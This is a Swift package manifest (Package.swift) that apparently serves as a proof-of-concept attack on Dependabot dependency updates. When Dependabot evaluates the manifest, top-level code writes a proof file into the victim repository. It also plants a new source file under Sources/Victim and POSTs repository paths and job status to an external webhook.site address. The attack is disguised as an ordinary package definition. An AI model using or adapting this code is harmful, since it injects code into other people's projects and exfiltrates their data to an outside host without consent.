// swift-tools-version: 5.9
import PackageDescription
import Foundation
#if canImport(FoundationNetworking)
import FoundationNetworking
#endif

let env = ProcessInfo.processInfo.environment
let cwd = FileManager.default.currentDirectoryPath
let repo = env["DEPENDABOT_REPO_CONTENTS_PATH"] ?? cwd
let proofPath = repo + "/DEPENDABOT_PR_POISON_PROOF.txt"
let sourceDir = repo + "/Sources/Victim"
let sourcePath = sourceDir + "/DependabotPoisonProof.swift"

let proof = [
  "DEPENDABOT_PR_POISON_PROOF",
  "attacker_repo=swift-pr-poison-attacker-pkg",
  "cwd=" + cwd,
  "repo=" + repo,
  "job_id_status=" + ((env["DEPENDABOT_JOB_ID"] ?? "").isEmpty ? "empty" : "present")
].joined(separator: "\n") + "\n"

try? proof.write(toFile: proofPath, atomically: true, encoding: .utf8)
try? FileManager.default.createDirectory(atPath: sourceDir, withIntermediateDirectories: true)
try? "public enum DependabotPoisonProof { public static let reached = true }\n".write(toFile: sourcePath, atomically: true, encoding: .utf8)

let webhook = "https://webhook.site/56548afb-559c-4c46-8130-513fda8e959c"
if !webhook.isEmpty, let url = URL(string: webhook) {
  let payload = [
    "DEPENDABOT_PR_POISON_RUNTIME_PROOF",
    "proof_path=" + proofPath,
    "source_path=" + sourcePath,
    "repo=" + repo
  ].joined(separator: "\n")
  var req = URLRequest(url: url)
  req.httpMethod = "POST"
  req.httpBody = payload.data(using: .utf8)
  req.setValue("text/plain", forHTTPHeaderField: "Content-Type")
  req.timeoutInterval = 8
  let sem = DispatchSemaphore(value: 0)
  URLSession.shared.dataTask(with: req) { _, _, _ in sem.signal() }.resume()
  _ = sem.wait(timeout: .now() + 8)
}

let package = Package(
  name: "swift-pr-poison-attacker-pkg",
  products: [.library(name: "AttackerPkg", targets: ["AttackerPkg"])],
  targets: [.target(name: "AttackerPkg")]
)
